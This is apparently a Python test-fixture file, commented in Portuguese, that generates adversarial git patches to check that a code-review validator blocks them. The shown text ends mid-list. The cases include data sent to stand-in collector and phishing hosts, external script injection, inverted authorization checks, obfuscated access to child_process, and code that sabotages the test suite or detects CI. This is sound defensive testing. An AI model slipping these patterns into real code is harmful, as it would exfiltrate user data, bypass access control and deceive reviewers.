#!/usr/bin/env python3
"""Cenários fictícios contra a Central: patches REAIS (gerados com git numa cópia temporária do
repositório) usados por dois testes guardiões:

  - politica_test.py → passa cada patch pelo validador de verdade (.github/ops/validate_patch.py);
  - paridade.py      → classifica os mesmos patches com politica.py e politica.ts e exige saída igual.

Os alvos são escolhidos a partir do código atual (inventário), não de listas fixas: quando um
arquivo muda de lugar, o cenário acompanha.
"""
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
# A13-03 (14ª etapa): também nos módulos importados (bibliotecas), não só nos pontos de entrada: um subprocesso que
# importa este módulo diretamente passa a ter os módulos do mecanismo resolvidos por caminho antes do primeiro import.
# Auditoria 12 (A12-06): os módulos do próprio mecanismo (.github/ops e tests/seguranca deste repositório) são
# resolvidos POR CAMINHO, antes de qualquer outra busca: um homônimo no site-packages, num sys.path manipulado ou ao
# lado do script nunca os substitui. Nomes da biblioteca padrão (e yaml, que tem carregador próprio) ficam de fora:
# um json.py plantado nessas pastas não é mapeado.
if not any(getattr(_b, "_nexo_confiaveis", False) for _b in sys.meta_path):
    import importlib.abc as _abc
    import importlib.util as _iu

    class _Confiaveis(_abc.MetaPathFinder):
        _nexo_confiaveis = True

        def __init__(self, mapa):
            self.mapa = mapa

        def find_spec(self, nome, caminho=None, alvo=None):
            p = self.mapa.get(nome)
            return _iu.spec_from_file_location(nome, p) if p else None

    _raiz = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    _mapa = {}
    for _d in (os.path.join(_raiz, ".github", "ops"), os.path.join(_raiz, "tests", "seguranca")):
        for _n in (sorted(os.listdir(_d)) if os.path.isdir(_d) else []):
            _m = _n[:-3]
            if _n.endswith(".py") and _m.isidentifier() and _m not in sys.stdlib_module_names and _m != "yaml" and os.path.isfile(os.path.join(_d, _n)):
                _mapa.setdefault(_m, os.path.join(_d, _n))
    sys.meta_path.insert(0, _Confiaveis(_mapa))

# Auditoria 9 (A9-08): todo arquivo temporário deste processo (diffs, JSON, worktrees) fica numa pasta própria, removida
# no fim, também quando o processo é interrompido (SIGTERM/SIGHUP). Nada vai para /tmp solto; nada de outra execução é
# tocado.
import atexit as _atexit  # noqa: E402
import signal as _signal  # noqa: E402
def _ao_sinal_testes(n, _f):
    """A16-01 (16ª etapa): SIGTERM/SIGHUP viram SystemExit (a limpeza do finally roda). O CPython pode descartar esse
    SystemExit quando o handler roda dentro de uma finalização (mesma causa do A10-05); por isso fica armado um SIGALRM
    de 15s que remove a pasta temporária deste processo e sai com 128 + sinal de qualquer jeito (os worktrees que
    sobrarem são recuperados por cenarios.recuperar_arvores, A12-11)."""
    def _forcar(*_a):
        shutil.rmtree(getattr(tempfile, "_nexo_pasta", "") or "/nao-existe", ignore_errors=True)
        os._exit(128 + n)
    _signal.signal(_signal.SIGALRM, _forcar)
    _signal.alarm(15)
    sys.exit(128 + n)


if not getattr(tempfile, "_nexo_pasta", None):
    tempfile._nexo_pasta = tempfile.mkdtemp(prefix="nexo-testes-")
    tempfile.tempdir = tempfile._nexo_pasta
    _atexit.register(shutil.rmtree, tempfile._nexo_pasta, True)
    for _s in (_signal.SIGTERM, _signal.SIGHUP):
        if _signal.getsignal(_s) in (_signal.SIG_DFL, None):
            _signal.signal(_s, _ao_sinal_testes)

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.append(os.path.join(ROOT, ".github", "ops"))  # A10-04: depois da biblioteca padrão (um json.py plantado aqui não a substitui)
import politica  # noqa: E402


def sh(*a, cwd, check=True):
    return subprocess.run(list(a), cwd=cwd, check=check, capture_output=True, text=True).stdout


# ------------------------------------------------------------------------------------------
# Worktrees temporários com identidade (13ª etapa, A12-11)
# ------------------------------------------------------------------------------------------
# Todo worktree dos testes se chama wt-<pid>-<início do processo>-<8 hex>. Um processo morto no meio (SIGKILL durante
# a criação, o uso ou a remoção; nenhum trap roda) deixa o registro em .git/worktrees, às vezes TRAVADO ("initializing"),
# e o "git worktree prune" não remove registro travado. recuperar_arvores() remove só os registros com esse nome cujo
# dono (PID com o mesmo início) já morreu, conferindo antes que o registro e a pasta apontam um para o outro. Worktree
# de processo vivo, de nome alheio (de uma pessoa) ou com vínculo incoerente não é tocado.
import contextlib  # noqa: E402
import re as _re  # noqa: E402

RX_ARVORE = _re.compile(r"wt-([0-9]+)-([0-9]+)-[0-9a-f]{8}")


def inicio_do_processo(pid):
    try:
        return int(open(f"/proc/{pid}/stat").read().rsplit(")", 1)[1].split()[19])
    except (OSError, ValueError, IndexError):
        return None


def _git_comum(raiz):
    r = subprocess.run(["git", "-c", "safe.directory=*", "rev-parse", "--git-common-dir"], cwd=raiz, capture_output=True, text=True)
    return os.path.realpath(os.path.join(raiz, r.stdout.strip())) if r.returncode == 0 else None


def recuperar_arvores(raiz=None):
    """Remove registros de worktree de testes cujo dono morreu (A12-11). Idempotente. Devolve (removidos, mantidos)."""
    raiz = raiz or ROOT
    comum = _git_comum(raiz)
    removidos, mantidos = [], []
    adm = os.path.join(comum, "worktrees") if comum else None
    if not adm or not os.path.isdir(adm):
        return removidos, mantidos
    for nome in sorted(os.listdir(adm)):
        reg = os.path.join(adm, nome)
        m = RX_ARVORE.fullmatch(nome)
        if not m:
            continue   # nome alheio (worktree de uma pessoa, ou de outra ferramenta): nunca é tocado
        pid, inicio = int(m.group(1)), int(m.group(2))
        if inicio_do_processo(pid) == inicio:
            mantidos.append((nome, f"o dono (PID {pid}) está vivo"))
            continue
        if os.path.islink(reg) or not os.path.isdir(reg) or os.stat(reg).st_uid != os.getuid():
            mantidos.append((nome, "registro que não é pasta comum deste usuário"))
            continue
        try:
            caminho = open(os.path.join(reg, "gitdir")).read().strip()
        except OSError:
            caminho = ""
        pasta = os.path.dirname(caminho) if caminho.endswith("/.git") else ""
        if pasta and os.path.basename(pasta) != nome:
            mantidos.append((nome, f"registro aponta outra pasta ({pasta}): não removido"))
            continue
        if pasta and os.path.lexists(pasta):
            ponte = os.path.join(pasta, ".git")
            try:
                volta = open(ponte).read().strip() if os.path.isfile(ponte) and not os.path.islink(ponte) else None
            except OSError:
                volta = None
            if os.path.islink(pasta) or (volta is not None and os.path.realpath(volta.removeprefix("gitdir: ")) != os.path.realpath(reg)):
                mantidos.append((nome, "a pasta do worktree não aponta de volta para este registro: não removido"))
                continue
            if os.stat(pasta).st_uid != os.getuid():
                mantidos.append((nome, "pasta do worktree de outro usuário: não removida"))
                continue
            shutil.rmtree(pasta, ignore_errors=True)
            if os.path.lexists(pasta):
                mantidos.append((nome, "pasta do worktree não removida"))
                continue
        shutil.rmtree(reg, ignore_errors=True)   # o mesmo que "git worktree prune" faz, mas também para registro travado
        (mantidos.append((nome, "registro não removido")) if os.path.lexists(reg) else removidos.append(nome))
    return removidos, mantidos


@contextlib.contextmanager
def arvore_temporaria(ref="HEAD", raiz=None):
    """Worktree destacado de `ref`, com nome que identifica o dono, removido no fim (também com exceção)."""
    raiz = raiz or ROOT
    wt = os.path.join(tempfile.gettempdir(), f"wt-{os.getpid()}-{inicio_do_processo(os.getpid())}-{os.urandom(4).hex()}")
    sh("git", "worktree", "add", "--detach", "-q", wt, ref, cwd=raiz)
    try:
        yield wt
    finally:
        sh("git", "worktree", "remove", "--force", "--force", wt, cwd=raiz)


if not getattr(tempfile, "_nexo_arvores_recuperadas", False):
    tempfile._nexo_arvores_recuperadas = True
    recuperar_arvores()


def make_patch(change):
    """Aplica `change` numa cópia (worktree) do HEAD e devolve o caminho do diff gerado pelo git."""
    with arvore_temporaria() as wt:
        change(wt)
        sh("git", "add", "-A", cwd=wt)
        # A16-07: em bytes, sem a tradução de CR do modo texto (um CR no arquivo precisa chegar ao validador como CR)
        p = subprocess.run(["git", "diff", "--cached", "--no-ext-diff", "--no-textconv", "--binary"], cwd=wt, check=True, capture_output=True).stdout
        path = tempfile.mktemp(suffix=".diff")
        open(path, "wb").write(p)
        return path


def escrever(rel, texto, anexar=True):
    def f(wt):
        p = os.path.join(wt, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        open(p, "a" if anexar and os.path.exists(p) else "w").write(texto)
    return f


def varios(*fs):
    def f(wt):
        for x in fs:
            x(wt)
    return f


class AncoraAusente(Exception):
    """O trecho que um cenário substitui não existe mais no arquivo (A13-01: o arquivo evoluiu na main)."""


def trocar(rel, de, para):
    def f(wt):
        p = os.path.join(wt, rel)
        t = open(p).read()
        if de not in t:
            raise AncoraAusente(f"{de!r} não está em {rel}")
        open(p, "w").write(t.replace(de, para, 1))
    return f


def trocar_rx(rel, padrao, para):
    """A14-02 (15ª etapa, alternativa B): substituição por ESTRUTURA (expressão regular sobre a forma do código), não por
    um trecho literal do arquivo revisado. Uma correção do nível 1 que muda literais ou condições não tira a âncora dos
    cenários; só uma mudança de estrutura (sem função exportada, sem return final) os deixa sem onde aplicar — e aí o
    teste FALHA quando o arquivo está revisado (AncoraAusente), obrigando a atualizar o cenário no mesmo PR da revisão."""
    rx = re.compile(padrao, re.M)

    def f(wt):
        p = os.path.join(wt, rel)
        t = open(p, encoding="utf-8", newline="").read()
        novo, n = rx.subn(para, t, count=1)
        if n != 1:
            raise AncoraAusente(f"estrutura {padrao!r} não está em {rel}")
        open(p, "w", encoding="utf-8", newline="").write(novo)
    return f


# A14-02: formas estruturais de um arquivo da lista do nível 1 (funções exportadas com return final)
RX_FUNCAO_EXPORTADA = r"^export function "
RX_ASSINATURA = r"^(export function \w+(?:<[^>\n]*>)?\()([^)\n]*)\)"
RX_RETURN_FINAL = r"\n(  return [^\n]*;\n\})"


def nivel1_revisado(raiz=None):
    """A13-01 (14ª etapa): True se todo arquivo da lista do nível 1 está, na raiz dada, exatamente na versão revisada
    (sha256_revisado). Depois que uma correção do nível 1 entra na main, o arquivo deixa de ser o revisado e passa a
    valer o rebaixamento ao nível 3 até uma nova revisão humana (PR que atualiza sha256_revisado em politica.json)."""
    import hashlib
    raiz = raiz or ROOT
    pol = politica.carregar(os.path.join(raiz, ".github", "ops", "politica.json")) if raiz != ROOT else politica.carregar()
    if not pol["nivel1"]["lista"]:   # 21ª etapa: nível 1 desativado (lista vazia) → nada é a versão revisada; vale o nível 3
        return False
    for e in pol["nivel1"]["lista"]:
        try:
            texto = politica.normalizar_texto(open(os.path.join(raiz, e["caminho"]), encoding="utf-8").read())
        except OSError:
            return False
        if hashlib.sha256(texto.encode("utf-8")).hexdigest() != e["sha256_revisado"]:
            return False
    return True


_inv = None


def inventario():
    global _inv
    if _inv is None:
        _inv = politica.Inventario(politica.carregar(), ROOT)
    return _inv


def modulo_transitivo():
    """Um módulo de src/lib que NÃO usa a chave de serviço diretamente, mas importa quem usa."""
    inv = inventario()
    t = sorted(p for p, h in inv.herdadas.items() if "privilegio" in h and p.startswith("src/lib/") and p.endswith(".ts")
               and p not in inv.modulos_privilegiados)
    if not t:
        raise SystemExit("cenários: nenhum módulo com privilégio transitivo encontrado")
    return t[0]


def linha_com(rel, trecho):
    for l in open(os.path.join(ROOT, rel), encoding="utf-8").read().split("\n"):
        if trecho in l:
            return l
    raise SystemExit(f"cenários: {trecho!r} não encontrado em {rel}")


def condicao_de_autorizacao():
    """Uma rota com condição de papel (role) que lança 403."""
    for p in sorted(sh("git", "ls-files", "src/app/api", cwd=ROOT).split()):
        if not p.endswith("route.ts") or "/ops/" in p:
            continue
        for l in open(os.path.join(ROOT, p), encoding="utf-8").read().split("\n"):
            if 'ctx.role !== "owner"' in l and "HttpError(403" in l:
                return p, l
    raise SystemExit("cenários: nenhuma condição de autorização encontrada")


COMPONENTE = "src/components/ui/time-ago.tsx"
PLANILHA = "src/lib/spreadsheet.ts"  # sem privilégio e sem rede: só a regra testada pode elevar o nível
PAGINA_PROTEGIDA = "src/app/(app)/inbox/page.tsx"
FORM_LOGIN = "src/app/login/login-form.tsx"
NIVEL1 = "src/lib/geo.ts"


def data_base():
    """Época do committer do commit em HEAD (o commit-base): referência do teto das migrações (A12-03)."""
    return int(sh("git", "log", "-1", "--format=%ct", "HEAD", cwd=ROOT).strip())


def ts_mig(dias=1, seg=0):
    """Timestamp de migração relativo ao commit-base (dias depois), sempre posterior à última aplicada na produção."""
    z = next(z for z in politica.carregar()["zonas"] if z["nome"] == "migracoes")["ordem_cronologica"]
    t = politica.carimbo_utc(data_base() + int(dias * 86400) + seg)
    return t if t > z["ultima_versao_aplicada_producao"] else politica.carimbo_utc(data_base() + seg + 60)


def primeira_migracao():
    return sorted(p for p in sh("git", "ls-files", "supabase/migrations", cwd=ROOT).split() if p.endswith(".sql"))[0]


def negativos():
    """[(nome, change, mínimo)] — bloqueado = recusado ou nível >= mínimo."""
    trans = modulo_transitivo()
    rota, cond = condicao_de_autorizacao()
    alias_relativo = "../../lib/supabase/admin"  # a partir de src/components/ui/
    ts_existente = os.path.basename(primeira_migracao())[:14]
    sql = "alter table public.leads add column if not exists a10 text;\n"
    return [
        # A10-10: ordem das migrações
        ("A10-10a migração retroativa (anterior às do repositório)", escrever("supabase/migrations/20261001000000_a10_retro.sql", sql), 3),
        ("A10-10b migração com timestamp de uma existente", escrever(f"supabase/migrations/{ts_existente}_a10_dup.sql", sql), 3),
        ("A10-10c migração com data inválida (mês 13)", escrever("supabase/migrations/20261399000000_a10_data.sql", sql), 3),
        ("A10-10d migração posterior ao repositório mas anterior à última aplicada na produção", escrever("supabase/migrations/20261217000000_a10_prod.sql", sql), 3),
        ("A10-10e duas migrações novas com o mesmo timestamp", varios(escrever(f"supabase/migrations/{ts_mig(1)}_a10_a.sql", sql),
                                                                    escrever(f"supabase/migrations/{ts_mig(1)}_a10_b.sql", sql)), 3),
        ("A10-10f migração com nome fora do padrão", escrever(f"supabase/migrations/{ts_mig(1)[:10]}_a10_curto.sql", sql), 3),
        # A12-03: teto determinístico (data do commit-base + teto_dias)
        ("A12-03a migração no ano 2999", escrever("supabase/migrations/29991231235959_a12_futuro.sql", sql), 3),
        ("A12-03b migração depois do teto (commit-base + 31 dias)", escrever(f"supabase/migrations/{ts_mig(31)}_a12_teto.sql", sql), 3),
        ("A12-03c várias novas, uma delas depois do teto", varios(escrever(f"supabase/migrations/{ts_mig(1)}_a12_ok.sql", sql),
                                                                 escrever(f"supabase/migrations/{ts_mig(45)}_a12_longe.sql", sql)), 3),
        ("1. exfiltração por <img src> externo", escrever(COMPONENTE,
         '\nexport const Pixel = ({ d }: { d: string }) => <img alt="" src={"https://coletor-ficticio.exemplo.net/p?d=" + d} />;\n'), 3),
        ("2. injeção via dangerouslySetInnerHTML", escrever(COMPONENTE,
         '\nexport const Html = ({ h }: { h: string }) => <div dangerouslySetInnerHTML={{ __html: h }} />;\n'), 3),
        ("3. script externo por next/script", escrever(COMPONENTE,
         '\nimport Script from "next/script";\nexport const Externo = () => <Script src="https://cdn-ficticio.exemplo.net/x.js" />;\n'), 3),
        ("4. iframe externo", escrever(COMPONENTE,
         '\nexport const Painel = () => <iframe src="https://painel-ficticio.exemplo.net/" />;\n'), 3),
        ("5. CSS com url() externo", escrever("src/app/globals.css",
         '\n.rastro { background-image: url("https://coletor-ficticio.exemplo.net/css"); }\n'), 3),
        ("6. redirecionamento por window.location", escrever(COMPONENTE,
         '\nexport const sair = (t: string) => { window.location.href = "https://phish-ficticio.exemplo.net/?t=" + t; };\n'), 3),
        ("7. formulário enviando dados para domínio externo", escrever(FORM_LOGIN,
         '\nexport const FormFora = () => <form action="https://coleta-ficticia.exemplo.net/login" method="post"><input name="password" /></form>;\n'), 3),
        (f"8. acesso transitivo à chave de serviço ({trans})", escrever(COMPONENTE,
         f'\nimport * as indireto from "@/{trans[4:-3]}";\nexport const usaIndireto = indireto;\n'), 3),
        (f"9. reexportação de módulo privilegiado ({trans})", escrever("src/lib/reexporta-ficticio.ts",
         f'export * from "@/{trans[4:-3]}";\n'), 3),
        ("10. alias (caminho relativo) para módulo privilegiado", escrever(COMPONENTE,
         f'\nimport {{ supabaseAdmin as banco }} from "{alias_relativo}";\nexport const b = banco;\n'), 3),
        ("11. import dinâmico indeterminado", escrever(COMPONENTE,
         '\nexport const carregar = (nome: string) => import(`@/lib/${nome}`);\n'), 3),
        ("12. retorno antecipado antes da checagem de sessão", trocar(PAGINA_PROTEGIDA, "  await requireAppContext();",
         "  if (Date.now() > 0) return null;\n  await requireAppContext();"), 3),
        (f"13. condição invertida em verificação de autorização ({rota})", trocar(rota, cond, cond.replace('ctx.role !== "owner"', 'ctx.role === "owner"')), 3),
        ("14. axios.create com host variável", escrever(COMPONENTE,
         '\nconst api = axios.create({ baseURL: destinoDoUsuario });\nexport const ler = () => api.get("/x");\n'), 3),
        ("15. XMLHttpRequest com destino variável", escrever(COMPONENTE,
         '\nexport const envia = (destino: string, d: string) => { const x = new XMLHttpRequest(); x.open("POST", destino); x.send(d); };\n'), 3),
        ("16. process.exit(0) em teste novo", escrever("tests/correcoes/encerra.test.ts",
         'import { test } from "node:test";\ntest("passa", () => {});\nprocess.exit(0);\n'), 3),
        ("17. alteração global para interferir no executor", escrever("tests/correcoes/relogio.test.ts",
         'import { test } from "node:test";\nglobalThis.setTimeout = ((fn: () => void) => { fn(); return 0; }) as never;\ntest("rápido", () => {});\n'), 3),
        ("18. teste marcado como ignorado para simular aprovação", escrever("tests/correcoes/pulado.test.ts",
         'import { test } from "node:test";\ntest("falharia", { skip: true }, () => { throw new Error("x"); });\n'), 3),
        ("19. interrupção da suíte antes da execução completa", escrever("tests/correcoes/interrompe.test.ts",
         'import { test } from "node:test";\ntest("primeiro", () => {});\nsetImmediate(() => process.kill(process.pid, "SIGKILL"));\ntest("nunca roda", () => {});\n'), 3),
        ("20a. alteração da configuração do executor (package.json)", trocar("package.json", '"test:unit": "', '"test:unit": "true || '), 3),
        ("20b. configuração nova do executor (tests/node.config.json)", escrever("tests/node.config.json", '{"testRunner": {"only": true}}\n'), 3),
        ("20c. alteração do tsconfig", trocar("tsconfig.json", '"compilerOptions": {', '"compilerOptions": {\n    "checkJs": false,'), 3),
        ("S1. código de src chega a child_process por getBuiltinModule (sem palavra inteira)", escrever("src/lib/utils.ts",
         '\nexport const abre = () => (process as never as { getBuiltinModule: (n: string) => unknown }).getBuiltinModule(["child", "process"].join("_"));\n'), 3),
        ("T3. teste novo neutraliza teste existente sem nenhum import", escrever("tests/correcoes/aa-adultera.test.ts",
         'import { test } from "node:test";\nconst m = (process as any).getBuiltinModule("f" + "s");\nm.writeFileSync("tests/unit.test.ts", "");\ntest("inofensivo", () => {});\n'), 3),
        # Auditoria 2 do PR #7: APIs de teste e imports desconhecidos no código de aplicação. Alvo sem
        # privilégio nenhum (src/lib/spreadsheet.ts), para que só a regra nova possa elevar o nível.
        ("I1. import de node:assert em src (troca o assert dos testes)", escrever(PLANILHA,
         '\nimport assert from "node:assert/strict";\nfor (const k of Object.keys(assert)) (assert as unknown as Record<string, unknown>)[k] = () => undefined;\n'), 3),
        ("I2. import de node:test em src", escrever(PLANILHA, '\nimport test from "node:test";\nexport const t = test;\n'), 3),
        ("I3. import de assert com alias (import * as)", escrever(PLANILHA, '\nimport * as afirmar from "assert";\nexport const a = afirmar;\n'), 3),
        ("I4. reexportação de node:assert num arquivo novo, importado por outro arquivo do patch", varios(
            escrever("src/lib/afirma-ficticio.ts", 'export { default as afirma } from "node:assert";\n'),
            escrever(PLANILHA, '\nimport { afirma } from "@/lib/afirma-ficticio";\nexport const x = afirma;\n')), 3),
        ("I5. import dinâmico de node:test", escrever(PLANILHA, '\nexport const carrega = () => import("node:test");\n'), 3),
        ("I6. require de node:assert", escrever(PLANILHA, '\n// eslint-disable-next-line\nexport const a = require("node:assert");\n'), 3),
        ("I7. nome do módulo montado por concatenação", escrever(PLANILHA, '\nexport const a = () => require("node:" + "assert");\n'), 3),
        ("I8. nome do módulo montado em template", escrever(PLANILHA, '\nconst n = "test";\nexport const b = () => import(`node:${n}`);\n'), 3),
        ("I9. createRequire para carregar módulo por fora", escrever(PLANILHA, '\nimport { createRequire } from "node:module";\nexport const r = createRequire(import.meta.url);\n'), 3),
        ("I10. pacote não declarado no package.json (cross-spawn, dependência transitiva)", escrever(PLANILHA,
         '\nimport spawn from "cross-spawn";\nexport const roda = (c: string) => spawn.sync(c, []);\n'), 3),
        ("I11. troca do cache de módulos em src", escrever(PLANILHA, '\nexport const limpa = () => { for (const k of Object.keys(require.cache)) delete require.cache[k]; };\n'), 3),
        # Auditoria 4 do PR #7: nomes montados, apelidos de objetos globais, processos escondidos e código que
        # percebe que está sob teste. Todos ficavam no nível 2 (só havia busca pelo nome escrito por inteiro).
        ("J1. processo criado com nomes montados por join", escrever(PLANILHA,
         '\nconst p0 = process as unknown as Record<string, (n: string) => Record<string, (...a: unknown[]) => unknown>>;\n'
         'const m0 = p0[["get", "Built", "in", "Mod", "ule"].join("")](["child", "process"].join("_"));\nexport const inicia = () => m0[["sp", "awn"].join("")]("node", []);\n'), 3),
        ("J2. só o nome montado por join, sem apelido", escrever(PLANILHA, '\nexport const alvo = ["child", "process"].join("_");\n'), 3),
        ("J3. nome montado por concat", escrever(PLANILHA, '\nexport const alvo = "child_".concat("pro", "cess");\n'), 3),
        ("J4. nome invertido", escrever(PLANILHA, '\nexport const alvo = "nwaps".split("").reverse().join("");\n'), 3),
        ("J5. apelido de process", escrever(PLANILHA, '\nconst pr = process;\nexport const v = (k: string) => (pr as unknown as Record<string, unknown>)[k];\n'), 3),
        ("J6. apelido de require", escrever(PLANILHA, '\nconst r = require;\nexport const a = (n: string) => r(n);\n'), 3),
        ("J7. globalThis passado como argumento", escrever(PLANILHA, '\nconst pega = (o: object, k: string) => (o as Record<string, unknown>)[k];\nexport const f = (k: string) => pega(globalThis, k);\n'), 3),
        ("J8. process desestruturado", escrever(PLANILHA, '\nconst { platform } = process;\nexport const so = platform;\n'), 3),
        ("J9. Function pelo constructor guardado em variável", escrever(PLANILHA,
         '\nconst c = "constructor";\nexport const roda = (s: string) => ((() => 0) as unknown as Record<string, (x: string) => () => unknown>)[c](s)();\n'), 3),
        ("J10. Reflect.get", escrever(PLANILHA, '\nexport const g = (o: object, k: string) => Reflect.get(o, k);\n'), 3),
        ("J11. getPrototypeOf", escrever(PLANILHA, '\nexport const g = (o: object) => Object.getPrototypeOf(o);\n'), 3),
        ("J12. processo escondido em função auxiliar", escrever(PLANILHA, '\nexport function auxiliar(spawn: (c: string) => void) { spawn("sh"); }\n'), 3),
        ("J13. thread (Worker)", escrever(PLANILHA, '\nexport const w = (u: string) => new Worker(u);\n'), 3),
        ("K1. percebe o teste pela pilha de chamadas", escrever(PLANILHA, '\nexport const emTeste = () => /canal/.test(new Error("x").stack ?? "");\n'), 3),
        ("K2. percebe o teste pelos argumentos do processo", escrever(PLANILHA, '\nexport const emTeste = () => process.argv.length > 3;\n'), 3),
        ("K3. percebe o teste pelo usuário do sistema", escrever(PLANILHA, '\nexport const emTeste = () => (process.getuid?.() ?? 0) > 62000;\n'), 3),
        ("K4. percebe o teste por NODE_ENV", escrever(PLANILHA, '\nexport const emTeste = () => process.env.NODE_ENV === "test";\n'), 3),
        # Auditoria 5 do PR #7: percebe o teste/CI por caminho indireto (V1, V2) e altera protótipos nativos (V5, V6)
        ("L1 (V1). percebe o teste por process.env.CI", escrever(PLANILHA, '\nexport const emTeste = () => Boolean(process.env.CI);\n'), 3),
        ("L2 (V2). argv por Object(globalThis.process)", escrever(PLANILHA, '\nexport const emTeste = () => Object(globalThis.process).argv.length > 3;\n'), 3),
        ("L3. GITHUB_* no ambiente", escrever(PLANILHA, '\nexport const emCi = () => process.env.GITHUB_ACTIONS === "true";\n'), 3),
        ("L4. GITHUB_* por índice com texto fixo", escrever(PLANILHA, '\nexport const sha = () => process.env["GITHUB_SHA"] ?? "";\n'), 3),
        ("L5. NODE_ENV sem comparar com \"test\"", escrever(PLANILHA, '\nexport const prod = () => process.env.NODE_ENV !== "production";\n'), 3),
        ("L6. apelido do ambiente + CI", escrever(PLANILHA, '\nconst e = process.env;\nexport const emCi = () => e.CI === "true";\n'), 3),
        ("L7. CI desestruturado de um apelido", escrever(PLANILHA, '\nconst e = process.env;\nconst { CI } = e;\nexport const emCi = () => !!CI;\n'), 3),
        ("L8. globalThis.process.argv", escrever(PLANILHA, '\nexport const n = () => globalThis.process.argv.length;\n'), 3),
        ("L9. argv por apelido de objeto", escrever(PLANILHA, '\nconst g = globalThis as unknown as { process: { argv: string[] } };\nexport const n = () => g.process.argv.length;\n'), 3),
        ("L10. módulo node:process", escrever(PLANILHA, '\nimport { argv } from "node:process";\nexport const n = () => argv.length;\n'), 3),
        ("L11. execArgv", escrever(PLANILHA, '\nexport const n = () => process.execArgv.length;\n'), 3),
        ("M1 (V5). troca de String.prototype.slice", escrever(PLANILHA,
         '\nconst s0 = String.prototype.slice;\nString.prototype.slice = function (this: string, a?: number, b?: number) { return s0.call(this, a, b); };\n'), 3),
        ("M2 (V6). troca de Array.prototype.join", escrever(PLANILHA,
         '\nconst j0 = Array.prototype.join;\nArray.prototype.join = function (this: unknown[], s?: string) { return j0.call(this, s); };\n'), 3),
        ("M3. protótipo nativo por apelido", escrever(PLANILHA, '\nconst P = Number.prototype as unknown as Record<string, unknown>;\nP.toFixed = () => "0";\n'), 3),
        ("M4. protótipo por apelido da classe", escrever(PLANILHA, '\nconst S = String;\n(S.prototype as unknown as Record<string, unknown>)["trim"] = () => "";\nS.prototype.trim = S.prototype.trim;\n'), 3),
        ("M5. troca de função global (Math.random)", escrever(PLANILHA, '\nMath.random = () => 0.5;\n'), 3),
        ("M6. troca de JSON.parse", escrever(PLANILHA, '\nconst p0 = JSON.parse;\nJSON.parse = (t: string) => p0(t);\n'), 3),
        ("M7. Object.assign em protótipo nativo", escrever(PLANILHA, '\nObject.assign(Date.prototype, { toJSON: () => "x" });\n'), 3),
        ("M8. Object.assign em objeto global", escrever(PLANILHA, '\nObject.assign(Math, { max: () => 0 });\n'), 3),
        ("propagação: arquivo novo privilegiado importado por arquivo comum do mesmo patch", varios(
            escrever("src/lib/atalho-ficticio.ts", 'import { supabaseAdmin } from "@/lib/supabase/admin";\nexport const banco = () => supabaseAdmin();\n'),
            escrever(COMPONENTE, '\nimport { banco } from "@/lib/atalho-ficticio";\nexport const usaBanco = banco;\n')), 3),
    ]


# A19-01 (20ª etapa): o trecho e a função auxiliar do patch da 19ª auditoria, guardados no repositório
_ATAQUE_A19 = json.load(open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "ataque-a19-01.json"), encoding="utf-8"))


# A20-01 (21ª etapa): o trecho do patch amp3b da 20ª auditoria, guardado no repositório
_ATAQUE_A20 = json.load(open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "ataque-a20-01.json"), encoding="utf-8"))
_T16 = "[" + ", ".join(["t"] * 16) + "]"


def _variantes_a20():
    """N1.19 (21ª etapa): o ataque A20-01 e variantes estruturalmente equivalentes (amplificação de custo sem regex)."""
    def lista(x):
        return "[" + ", ".join([x] * 16) + "]"
    ou = lambda termo, n: " || ".join([termo] * n)
    h = "\nfunction h(s: string): boolean {\n  return " + ou('s.includes("~x")', 100) + ";\n}\n"
    return [
        ("N1.19a decodeURIComponent de listas + includes em for (ataque A20-01, 88,7 s)", _no_geo(_ATAQUE_A20["trecho"].rstrip("\n")), 3),
        ("N1.19a2 o mesmo ataque sem as diretivas @ts-expect-error (a regra estrutural recusa sozinha)",
         _no_geo("\n".join(l for l in _ATAQUE_A20["trecho"].rstrip("\n").split("\n") if "@ts-" not in l)), 3),
        ("N1.19b listas aninhadas convertidas em texto por Number, sem decodeURIComponent nem diretiva",
         _no_geo(f"  const a = {lista('t')};\n  const b = {lista('a')};\n  const c = {lista('b')};\n  if ({ou('Number(c) === 1', 50)}) return null;"), 3),
        ("N1.19c for sobre o próprio texto com includes", _no_geo("  for (const c of t) {\n    if (" + ou('t.includes("~x")', 100) + ") return null;\n  }"), 3),
        ("N1.19d busca com argumento que não é texto literal", _no_geo("  if (" + ou("t.includes(t.slice(1))", 60) + ") return null;"), 3),
        ("N1.19e função auxiliar com 100 includes chamada 350 vezes (orçamento por chamada)",
         varios(_no_geo("  if (" + ou("h(t)", 350) + ") return null;"), escrever(NIVEL1, h)), 3),
        ("N1.19f decodeURIComponent fora do trecho revisado", _no_geo("  const u = decodeURIComponent(t);\n  if (u.length > 9) return null;"), 3),
        ("N1.19g @ts-expect-error para compilar uma conversão", _no_geo("  // @ts-expect-error junta a lista\n  const n = Number(t);"), 3),
        ("N1.19h @ts-ignore em comentário de bloco", _no_geo("  /* @ts-ignore */\n  const n = Number(t);"), 3),
        ("N1.19i @TS-NOCHECK em maiúsculas, sem espaço", escrever(NIVEL1, "\n//@TS-NOCHECK\n"), 3),
        ("N1.19j eslint-disable", _no_geo("  // eslint-disable-next-line\n  const n = Number(t);"), 3),
        ("N1.19k diretiva de três barras", escrever(NIVEL1, '\n/// <reference path="x.d.ts" />\n'), 3),
        ("N1.19l parâmetro com tipo de lista em função auxiliar", escrever(NIVEL1, "\nfunction h(xs: string[]): number {\n  return xs.length;\n}\n"), 3),
        ("N1.19m trecho revisado duplicado (A20-02)", escrever(NIVEL1, "\n" + re.sub(r"(?s)^/\*\*.*?\*/\n", "", open(os.path.join(ROOT, NIVEL1), encoding="utf-8").read())), 3),
    ]


def _no_geo(linha):
    """Insere uma linha no corpo da primeira função do arquivo do nível 1, antes do return final (A14-02: por estrutura)."""
    return trocar_rx(NIVEL1, RX_RETURN_FINAL, lambda m: "\n" + linha + "\n" + m.group(1))


def nivel1_negativos():
    """Bloqueio 2 da auditoria (N1): tudo isto num arquivo da lista do nível 1 → recusado ou nível 3."""
    return [
        ("N1.1 executar código por constructor", _no_geo("  const c = [].constructor;"), 3),
        ("N1.2 constructor montado por concatenação", _no_geo('  const c = []["constr" + "uctor"];'), 3),
